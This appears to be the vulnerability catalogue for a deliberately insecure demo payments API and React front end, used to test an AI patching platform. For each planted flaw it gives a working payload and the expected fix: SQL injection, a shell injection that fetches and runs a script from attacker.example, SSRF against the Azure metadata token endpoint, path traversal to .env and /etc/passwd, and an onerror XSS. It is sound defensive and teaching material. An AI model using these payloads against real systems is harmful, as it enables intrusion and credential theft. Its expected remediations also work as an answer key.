# Seeded vulnerabilities — `baobao-payments-api`

This repo is **deliberately vulnerable**. It is dummy repo #1 in the Ba0Ba0
patch-automation POC (see [`../POC-PLAN.md`](../POC-PLAN.md) §1–§2). Every
vulnerability here is pinned, reproducible and re-seedable: re-seeding a demo is
just `git checkout` back to the vulnerable commit. Nothing in this repo is real
client IP.

This file is the **contract** the platform is demonstrated against — it lists
what is planted, how each is detected, and the exact expected remediation, so an
AI-authored or mechanical patch can be validated against a known-good answer.

---

## 0. Scenario coverage map

Planted vulnerabilities across **four** detection channels and **both tiers** (the
Express API and the React web UI in [`web/`](web/)), chosen so that every
POC-PLAN §2 scenario and every remediation channel is exercised by this one repo —
the container scenario included, so that de-scoping `baobao-batch-worker` (the §10
de-scope lever) never removes it from the demo.

**Backend / infrastructure (the Express API):**

| # | Class | Channel | Detected by | Remediation channel | POC scenario | §  |
|---|---|---|---|---|---|---|
| 1 | Vulnerable npm deps (×6) | SCA | `npm audit` / Trivy | dependency-bump PR (mechanical) | #1, and **#7** (false positive) | §1 |
| 2 | SQL injection | SAST | CodeQL `js/sql-injection` | AI code-fix + human review | #2 | §2 |
| 3 | OS command injection | SAST | CodeQL `js/command-line-injection` | AI code-fix + human review | #2, **#6** (e-CAB) | §3 |
| 4 | SSRF | SAST | CodeQL `js/request-forgery` | AI code-fix + human review | #2 | §4 |
| 5 | Path traversal | SAST | CodeQL `js/path-injection` | AI code-fix + human review | #2, **#8** (rollback trap) | §5 |
| 6 | Weak hash for a signature | SAST | CodeQL `js/weak-cryptographic-algorithm` | AI code-fix (mechanical-ish) | #2 | §6 |
| 7 | Insecure randomness | SAST | CodeQL `js/insecure-randomness` | AI code-fix (mechanical-ish) | #2 | §6 |
| 8 | Hardcoded API key | Secret | Gitleaks / TruffleHog / GH secret scanning | **rotate + Key Vault + history purge** | #2 (new channel) | §7 |
| 9 | Outdated base image | Container | Trivy image scan | base-image bump (mechanical) | #3 | §8 |

**Frontend (the React UI in [`web/`](web/)) — its own scannable target, mirroring the `baobao-customer-portal` role in POC-PLAN §1:**

| # | Class | Channel | Detected by | Remediation channel | POC scenario | §  |
|---|---|---|---|---|---|---|
| 10 | Reflected XSS | SAST | CodeQL `js/xss` | AI code-fix + human review | #2 | §10 |
| 11 | DOM-based XSS (via outdated `marked`) | SAST | CodeQL `js/xss` | AI code-fix + human review | #2 | §10 |
| 12 | Hardcoded key in the client bundle | Secret | Gitleaks / GH secret scanning | move server-side (env var is *not* enough) | #2 | §11 |
| 13 | Outdated frontend deps (`axios`, `marked`) | SCA | `npm audit` (in `web/`) | dependency-bump PR (mechanical) | #1 | §12 |

> **Why more than the original two.** The first cut planted only #1 and #2. That
> is too thin to prove the platform is general: one SAST finding is `n=1`, only
> one scanner runs so the ingestion/dedupe layer is never exercised, every
> dependency fix is a trivial patch bump, and — most importantly — **nothing trips
> scenario #8**, which POC-PLAN §2 calls one of the two scenarios that matter most
> for credibility. The frontend tier (§10–§12) adds a second codebase with its own
> `package.json`, so the platform must correlate findings across two apps in one
> repo, and it gives the demo a **UI to actually show the vulnerabilities**.

Everything here is still pinned, reproducible and re-seedable (`git checkout` the
vulnerable baseline). Every seeded secret (§7, §12) is randomly generated and
grants access to nothing. **No value in this repo is a real credential.**

---

## 1. SCA — pinned vulnerable npm dependencies (POC scenario #1)

Detected by `npm audit` / Trivy. Remediation channel: **dependency-bump PR**
(mostly mechanical — a clean semver bump, no LLM needed per POC-PLAN §7).

| Package (pinned) | Example CVE(s) | Severity | Fixed in | Used at |
|---|---|---|---|---|
| `jsonwebtoken@8.5.1` | CVE-2022-23529, -23539, -23540, -23541 | High/Critical | `9.0.0` | [`src/auth.ts`](src/auth.ts) |
| `minimist@1.2.5` | CVE-2021-44906 (prototype pollution) | Critical | `1.2.6` | [`scripts/seed.ts`](scripts/seed.ts) |
| `lodash@4.17.15` | CVE-2020-8203, CVE-2021-23337 | High | `4.17.21` | [`src/config.ts`](src/config.ts), [`src/routes/customers.ts`](src/routes/customers.ts) |
| `axios@0.21.1` | CVE-2021-3749 (ReDoS), SSRF advisories | High | `0.21.2`+ (recommend `1.x`) | [`src/external/fraud.ts`](src/external/fraud.ts) |
| `moment@2.29.1` | CVE-2022-31129 (ReDoS), CVE-2022-24785 | High | `2.29.4` | [`src/routes/transactions.ts`](src/routes/transactions.ts) |
| `express@4.18.2` | CVE-2024-45590 (body-parser DoS), CVE-2024-45296 (path-to-regexp ReDoS); CVE-2024-29041 (open redirect, moderate) | High | `4.21.2`+ | [`src/app.ts`](src/app.ts) |

> The express HIGH rating comes from the bundled body-parser/path-to-regexp CVEs
> (cleared in 4.20.0); `4.21.2` is the first version with **0** `npm audit`
> findings. The open-redirect CVE-2024-29041 alone is only moderate.

All six are genuinely imported and used, so these are real dependencies the code
relies on — not phantom manifest entries. SCA tooling flags them **by installed
version**, which is exactly what scenario #1 exercises (detect → bump),
independent of whether a given CVE's specific sink is reachable. The most directly
exercised paths are `jsonwebtoken` (token `sign`/`verify`) and `minimist`
(argument parsing); `lodash`, `axios` and `moment` are imported and called but not
necessarily along the exact vulnerable code path. The remediation — a version
bump — is identical either way.

**Expected remediation:** bump each to (at least) the "Fixed in" version and
re-run `npm audit` → 0 known vulnerabilities. `axios` 0.21 → 1.x is the one
non-trivial bump (the request/response API is compatible for our usage), so it is
a good candidate to route through the AI channel rather than the mechanical one.

**Doubles as scenario #7 (false positive / risk accepted).** A precise
reachability review shows most of these six CVEs' *specific sinks* are not on a
live request path, even though the package versions are genuinely flagged:

| Package | Vulnerable sink | Reachable here? |
|---|---|---|
| `jsonwebtoken` | `verify` with a `getKey`/JWKS callback or an asymmetric key | **No** — the key is a static symmetric string ([`src/config.ts`](src/config.ts)), so the algorithm-confusion CVEs cannot fire. |
| `axios` | outbound request to an attacker-controlled URL | **Partly** — the fraud call is skipped unless `FRAUD_API_URL` is set; but §4 adds a route that *does* reach axios with a user-controlled URL. |
| `moment` | parsing a long user-supplied **string** | **No** — only ever receives a `Date` from `pg`. |
| `lodash` | `merge`/`set` with attacker-controlled keys | **No** — `merge` runs over seven fixed config keys; `pick` takes a literal allowlist. |
| `minimist` | argv from an untrusted source | **No** — argv is operator/CI supplied. |
| `express` | `urlencoded` bodies, redirects, static serving | **No** — none are used. |

This is a genuine, defensible **risk-acceptance** exercise for the security lead
to record (scenario #7): the version bump is still correct hygiene, but "critical
CVE" ≠ "exploitable here", and the platform should be able to *show* that
distinction rather than blindly raising nine alarms. Route at least one of these
(recommended: `lodash` or `moment`) down the risk-accepted path with a recorded
justification and expiry, not a PR.

---

## 2. SAST — SQL injection (POC scenario #2)

- **Location:** [`src/routes/transactions.ts`](src/routes/transactions.ts) — `GET /api/transactions/search`
- **Class:** CWE-89, SQL injection
- **Detected by:** CodeQL `js/sql-injection` (query suite `security-extended`, run by [`.github/workflows/scan.yml`](.github/workflows/scan.yml))
- **Remediation channel:** **AI-authored code-fix PR + mandatory human review** (POC-PLAN §7 guardrails — logic changes never auto-merge)

The `status` query parameter flows untrusted, unsanitized, into a SQL string
built by concatenation and passed to `pool.query()`. The `customer_id` predicate
is scoped to the authenticated principal (a trusted, verified JWT claim), so
`status` is the **only** injectable value.

```
GET /api/transactions/search?status=settled' OR '1'='1
```

The tautology makes the `WHERE` clause
`customer_id = '<caller>' AND status = 'settled' OR '1'='1'` — true for every row,
overriding the caller scope. Authenticated as any customer, this leaks the entire
`transactions` table across all customers (runtime-verified: a normal call returns
only the caller's own rows; the injected call returns all rows across all three
seeded customers).

**Expected remediation** — parameterize the query (the surrounding routes in the
same file already show the safe pattern); `customerId` is the trusted
`req.auth.sub`, `status` is the untrusted input, both bound as parameters:

```ts
const sql =
  'SELECT id, customer_id, amount, currency, status, created_at ' +
  'FROM transactions WHERE customer_id = $1 AND status = $2 ' +
  'ORDER BY created_at DESC LIMIT 100';
const result = await pool.query(sql, [customerId, status]); // customerId = req.auth.sub
```

**Proof of fix (red → green, POC-PLAN §6):** a generated security test issues the
`' OR '1'='1` payload and asserts the response contains **only the caller's own
rows** (post-patch the injected `status` matches no rows, so the tautology no
longer leaks other customers). It must **fail against the pre-patch commit** (all
customers' rows returned) and **pass after the patch** — that recorded transition
is the strongest evidence artifact in the demo.

---

## 3. SAST — OS command injection (POC scenario #2 + #6 e-CAB)

- **Location:** [`src/routes/admin.ts`](src/routes/admin.ts) — `POST /api/admin/exports`
- **Class:** CWE-78, OS command injection
- **Detected by:** CodeQL `js/command-line-injection` (`security-extended`)
- **Remediation channel:** **AI code-fix PR + mandatory human review**

The operator-supplied `label` becomes a filename that is interpolated into a
shell string and passed to `child_process.exec`, which spawns `/bin/sh -c`. The
surrounding double quotes stop word-splitting but not command substitution or `;`,
so a label that closes the quote runs arbitrary shell as the API process:

```
POST /api/admin/exports
{"label": "q3\"; curl -s https://attacker.example/x.sh | sh; #", "status": "settled"}
```

That is **remote code execution inside the Container App revision**, which is why
this is the intended **scenario #6 (emergency / e-CAB)** case: internet-facing +
RCE, CVSS 3.1 **9.1** (`AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H`). The `requireRole('admin')`
gate is real, but the seeded admin password is published in the README (§4 below),
so treat privileges-required as effectively none — the severity + exposure route
it to the compressed e-CAB path (two approvers, standard CAB skipped).

`label` is **two sinks in one statement**: it is also concatenated into the path
handed to `writeFileSync`, which CodeQL reports separately as `js/path-injection`.
A patch that fixes only the shell call leaves that open — deliberately, so the
code-review gate has a real second defect to catch.

**Expected remediation:** never build a shell string — validate `label` against
`/^[A-Za-z0-9._-]{1,64}$/`, resolve the path and assert containment in
`EXPORT_DIR`, and use `execFile('gzip', ['-f', '--', csvPath])` (argv form, no
shell) or `zlib.createGzip()` (no subprocess at all).

---

## 4. SAST — server-side request forgery (POC scenario #2)

- **Location:** [`src/routes/admin.ts`](src/routes/admin.ts) — `POST /api/admin/fraud-provider/probe`
- **Class:** CWE-918, SSRF
- **Detected by:** CodeQL `js/request-forgery` (`security-extended`)
- **Remediation channel:** **AI code-fix PR + mandatory human review**

`url` is operator-controlled and fetched server-side with no scheme restriction,
no host allowlist and no rebinding guard, and the response body is echoed back —
a full **read** SSRF. Because it is a repo destined for Azure Container Apps, the
target that makes this matter is the instance metadata service:

```
POST /api/admin/fraud-provider/probe
{"url": "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"}
```

A successful call returns a **managed-identity access token** — a pivot from one
compromised revision to the subscription. It also reads `http://localhost:*` and
any RFC1918 address inside the VNet. `axios` 0.21.1 follows up to five redirects,
so an allowlist on only the initial URL is bypassable via a 302.

> Reachability note: IMDS additionally requires a `Metadata: true` header, which
> this handler does not send, so the *Azure-token* path needs that header added to
> land; plain internal HTTP services (`http://10.x`, `http://localhost:*`) are
> reachable exactly as written. The seeded finding is a real SSRF either way.

**Expected remediation:** allowlist the provider host from **config, not the
request**; require `https`; resolve the hostname and reject loopback/link-local/
private ranges; re-validate after each redirect or set `maxRedirects: 0`; and do
not return the upstream body to the caller.

---

## 5. SAST — path traversal (POC scenario #2 + #8 rollback trap)

- **Location:** [`src/routes/receipts.ts`](src/routes/receipts.ts) — `GET /api/receipts?file=`
- **Class:** CWE-22, path traversal
- **Detected by:** CodeQL `js/path-injection` (`security-extended`)
- **Remediation channel:** **AI code-fix PR + mandatory human review**

The `file` query parameter is joined to `RECEIPTS_DIR` and read with no
containment check; `path.join` resolves `..`, so any authenticated customer reads
any file the process can:

```
GET /api/receipts?file=../.env            <- DATABASE_URL and JWT_SECRET
GET /api/receipts?file=../../../../etc/passwd
```

Reading `.env` yields the signing secret, upgrading disclosure to full auth bypass
(mint a token for any customer). **Runtime-verified:** `?file=../.env.example`
returns a body containing `JWT_SECRET=dev-only-insecure-secret`.

**This is the scenario #8 trap — the single most important addition in this pass.**
`receipts/shared/terms-2024.txt` is a real document referenced by many receipts,
and [`tests/receipts.test.ts`](tests/receipts.test.ts) (part of the pre-existing
regression suite) asserts that `?file=shared/terms-2024.txt` returns `200`. So the
two fixes an AI reaches for first are **both wrong and both fail CI**:

- ✗ reject any `..` or `/` → breaks the legitimate nested `shared/` path
- ✗ reduce input to `basename(file)` → same

The **correct** fix resolves then asserts containment, keeping the suite green:

```ts
const target = resolve(RECEIPTS_DIR, file);
if (target !== RECEIPTS_DIR && !target.startsWith(RECEIPTS_DIR + sep)) {
  res.status(400).json({ error: 'invalid receipt path' });
  return;
}
```

A shortcut patch trips **auto-rollback** — which is exactly the safety story
scenario #8 exists to prove. Route the *first* AI attempt at this deliberately (or
let the model take the naive path) to demo red → blocked-at-gate → rollback, then
land the containment fix.

---

## 6. SAST — weak signature hash + insecure randomness (POC scenario #2)

- **Location:** [`src/crypto.ts`](src/crypto.ts) — `artifactSignature()` and `downloadToken()`
- **Classes:** CWE-327/CWE-328 (broken hash for a signature); CWE-338 (insecure PRNG)
- **Detected by:** CodeQL `js/weak-cryptographic-algorithm` and `js/insecure-randomness`
- **Remediation channel:** AI code-fix (small, self-contained — the *easy* SAST case)

`artifactSignature` signs export/receipt artifacts with `md5(payload + secret)` —
MD5 is collision-broken, and the unkeyed `hash(data + secret)` shape is also
length-extension-vulnerable. `downloadToken` mints a "one-time" download token
from `Math.random()`, whose V8 xorshift128+ state is recoverable from a few
observed outputs, so an attacker who sees one token predicts the next.

These two exist to give the strategy router an **easy, high-confidence** SAST
target that contrasts with the SQLi/command-injection cases: a mechanical
one-liner swap the confidence scorer should rate ≥85 and route to a
CODEOWNERS-reviewed PR rather than escalate.

**Expected remediation:** `createHmac('sha256', config.artifactSigningKey).update(payload).digest('hex')`
for the signature; `randomBytes(32).toString('hex')` for the token.

---

## 7. Secret — hardcoded fraud-provider API key (new remediation channel)

- **Location:** [`src/external/fraud.ts`](src/external/fraud.ts) — `FRAUD_API_KEY`
- **Class:** CWE-798, hardcoded credential
- **Detected by:** **Gitleaks** / TruffleHog / GitHub secret scanning (also CodeQL `js/hardcoded-credentials`)
- **Remediation channel:** **rotate → move to Key Vault → purge from git history**

A `fg_live_…` API key is committed and sent as `x-api-key` on the fraud call. The
value is randomly generated and unlocks nothing — its purpose is to exercise the
**one remediation channel the other findings don't touch**. A secret is not fixed
by merging a code PR: the old value lives in git history forever, so the channel
is *rotate the credential at the provider, move it to a Container Apps secret
backed by Key Vault, then rewrite history / invalidate*. That is a different
approval story (security lead, not code owner) and a different evidence artifact
(rotation timestamp, not a red→green test), which is why it earns its own scanner
job in [`scan.yml`](.github/workflows/scan.yml).

**Expected remediation:** read from `process.env.FRAUD_API_KEY` (Key-Vault-backed
secret), fail fast at boot when absent, and rotate — do not merely delete the line.

---

## 8. Container — outdated base image (POC scenario #3)

- **Location:** [`Dockerfile`](Dockerfile) — `FROM node:20.11.0-bookworm-slim`
- **Class:** CWE-1104, use of an outdated/unmaintained base
- **Detected by:** **Trivy** image scan
- **Remediation channel:** base-image bump (mechanical — no LLM)

Both build stages pin `node:20.11.0-bookworm-slim` (Jan 2024). Trivy reports two
layers: CVEs in the bundled Node runtime (CVE-2024-27982 request smuggling,
CVE-2024-27983 HTTP/2 DoS, CVE-2024-22019 chunked-encoding DoS) and CVEs in the
frozen Debian bookworm package set (openssl, glibc, zlib, libexpat, perl).

This lives here specifically so that de-scoping `baobao-batch-worker` never
removes the container scenario from the demo (POC-PLAN §10).

**Expected remediation:** bump both stages to a current 20.x (e.g.
`node:20.19-bookworm-slim` or later) and re-scan; acceptance is **0 criticals**
(POC-PLAN §2 scenario #3). Mature form pins by digest (`…@sha256:…`) so the base
cannot drift under a passing scan.

---

## 10. Frontend SAST — reflected + DOM-based XSS (POC scenario #2)

The React UI in [`web/`](web/) is a deliberately vulnerable target in its own
right (mirroring `baobao-customer-portal` in POC-PLAN §1), and it doubles as the
surface that *demonstrates* the backend findings through a browser.

**10a. Reflected XSS** — [`web/src/pages/Transactions.tsx`](web/src/pages/Transactions.tsx)

- **Class:** CWE-79 (reflected). **Detected by:** CodeQL `js/xss` (source = the
  axios response echoing the input; sink = React `dangerouslySetInnerHTML`).
- The `status` a user types is sent to the API, which echoes it back in
  `query.status`; the page renders that echo with `dangerouslySetInnerHTML`. A
  payload like `<img src=x onerror="alert(document.title)">` in the status box
  executes in the page. (Note: `<script>` inserted via `innerHTML` does *not*
  run — the working vector is an event-handler attribute like `onerror`, which is
  why the demo payload uses `<img onerror>`.) It compounds with the localStorage session
  ([`web/src/auth.tsx`](web/src/auth.tsx)): the injected script can read the JWT.
- **Expected fix:** render the echo as text (`{resp.query.status}`) — never via
  `dangerouslySetInnerHTML`.

**10b. DOM-based XSS** — [`web/src/pages/Receipts.tsx`](web/src/pages/Receipts.tsx)

- **Class:** CWE-79 (DOM). **Detected by:** CodeQL `js/xss` (source = the axios
  receipt response; sink = React `dangerouslySetInnerHTML`, with `marked.parse`
  modelled as a taint-propagating step because no sanitiser is configured).
- Receipt content is rendered through `marked` (pinned to the outdated 4.0.0 — see
  §12) and injected with `dangerouslySetInnerHTML`. `marked` does not sanitise, so
  embedded HTML/event-handler markup in the content runs. It chains with the
  backend path traversal (§5) to render the bytes of any server-readable file;
  a fully attacker-authored payload additionally requires control of a receipt
  file's contents.
- **Expected fix:** bump `marked` and sanitise its output with DOMPurify before
  rendering (or render as plain text).

> These two are why the answer to "can your platform patch a React frontend, not
> just a Node API?" is a live demo rather than a claim.

---

## 11. Frontend secret — API key hardcoded in the client bundle (POC scenario #2)

- **Location:** [`web/src/config.ts`](web/src/config.ts) — `ANALYTICS_WRITE_KEY`
- **Class:** CWE-798 / CWE-615. **Detected by:** Gitleaks / GitHub secret scanning.
- A `bawa_live_…` key is compiled straight into the JavaScript Vite ships to the
  browser — committed to the repo *and* public on the wire. The value is randomly
  generated and unlocks nothing.
- **Why it is a distinct lesson from §7:** the naive fix — move it to
  `import.meta.env.VITE_ANALYTICS_KEY` — gets it out of git but a `VITE_`-prefixed
  var is **still inlined into the public bundle**. The real fix is that a secret
  key must not live in the frontend at all: proxy the call through the API, or use
  a publishable/restricted key that is safe to expose. Good demo talking point:
  *"not every 'move it to an env var' fix actually fixes it."*

---

## 12. Frontend SCA — outdated `axios` and `marked` (POC scenario #1)

- **Location:** [`web/package.json`](web/package.json). **Detected by:** `npm audit` run in `web/`.
- `axios@0.21.1` ([`web/src/api.ts`](web/src/api.ts)) — same advisories as the
  backend pin; fixed in `1.x`.
- `marked@4.0.0` ([`web/src/pages/Receipts.tsx`](web/src/pages/Receipts.tsx)) —
  CVE-2022-21680 / CVE-2022-21681 (ReDoS); fixed in `4.0.10`. It is genuinely used
  to render receipts, so it ties directly to the DOM-XSS in §10b.
- **Verified:** `npm install` in `web/` reports 7 vulnerabilities (1 moderate, 6
  high). `axios` and `marked` are the two **direct** pins that drive this; the
  full set also pulls in transitive advisories (esbuild, vite, react-router). Fixed
  versions: `axios` — the ReDoS is cleared in `0.21.2`, a fully clean baseline
  needs the `1.x` line; `marked` — both ReDoS CVEs fixed in `4.0.10`.
- **Expected fix:** bump both direct pins and re-run `npm audit`.

---

## 13. What is intentionally NOT a planted "finding"

Documented so a reviewer isn't surprised, and so the platform's noise/dedup logic
has known context. These are real weaknesses in the code but are **demo-only
scaffolding**, not part of the scenario contract, and should be risk-accepted or
left as-is for the POC rather than patched:

- The published demo logins and the `dev-only-insecure-secret` default
  ([`src/config.ts`](src/config.ts), [`db/seed.sql`](db/seed.sql)) — the fixtures
  the demo runs on. They are what make §3–§5 exploitable without an admin, which
  is intended.
- Plaintext `password_demo`, wildcard CORS, no rate limiting, missing IDOR checks
  on the read routes, `/readyz` error disclosure, and the JWT-in-localStorage
  choice in the web UI. Real, but out of scope for the planted-finding contract
  above; they exist to keep the app small.
- The `|| true` on the human-readable `npm audit` step in `scan.yml` is
  intentional for the demo narrative — the machine-readable step beside it and the
  platform's policy engine are where enforcement actually happens.

---

## Re-seeding a demo

The vulnerable state *is* `main`. To reset after a patch has been merged in a
rehearsal, revert to the tagged vulnerable baseline and re-run the seed:

```bash
git checkout vuln-baseline    # tag the first commit of this repo
npm run seed -- --reset
```
